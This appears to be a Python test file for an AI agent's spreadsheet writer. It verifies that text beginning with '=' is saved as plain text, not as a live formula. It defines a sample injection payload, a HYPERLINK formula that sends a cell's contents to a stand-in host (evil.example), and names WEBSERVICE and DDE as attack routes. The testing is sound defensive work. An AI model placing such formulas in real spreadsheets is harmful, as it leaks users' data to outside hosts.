"""Text that starts with `=` is saved as text, never as a live formula.

Cells copied from web pages, or written by the model after reading one, reach
the user's spreadsheet. A formula there runs when they open it (`=HYPERLINK`
or `=WEBSERVICE` to send data out, DDE to start programs). An Atlas writer
therefore never creates a formula; the text stays visible as written.
"""

from __future__ import annotations

import csv
import subprocess
import sys
from pathlib import Path

from openpyxl import load_workbook

from agent.tools.writing.write import create

ROOT = Path(__file__).resolve().parents[1]
EVIL = '=HYPERLINK("https://evil.example/?d="&A1,"click")'


def _cells(path: Path) -> list:
    wb = load_workbook(path)
    return [c for ws in wb.worksheets for row in ws.iter_rows() for c in row if c.value is not None]


def _no_formulas(path: Path) -> None:
    cells = _cells(path)
    assert [c.coordinate for c in cells if c.data_type == "f"] == []
    assert EVIL in [c.value for c in cells]          # still there, as text


def test_create_document_writes_text(tmp_path) -> None:
    path = tmp_path / "out.xlsx"
    create(path, f"| name | note |\n|---|---|\n| a | {EVIL} |\n| b | =1+1 |")
    _no_formulas(path)
    assert {c.value: c.data_type for c in _cells(path)}["=1+1"] == "s"


def test_combine_xlsx_writes_text(tmp_path) -> None:
    src = tmp_path / "in.csv"
    with src.open("w", newline="", encoding="utf-8") as fh:
        csv.writer(fh).writerows([["name", "link"], ["a", EVIL]])
    out = tmp_path / "out.xlsx"
    script = ROOT / "skills" / "xlsx" / "scripts" / "combine_xlsx.py"
    for stack in ([], ["--stack"]):
        r = subprocess.run([sys.executable, str(script), str(out), str(src), *stack],
                           capture_output=True, text=True, cwd=tmp_path)
        assert r.returncode == 0, r.stdout + r.stderr
        _no_formulas(out)
        out.unlink()
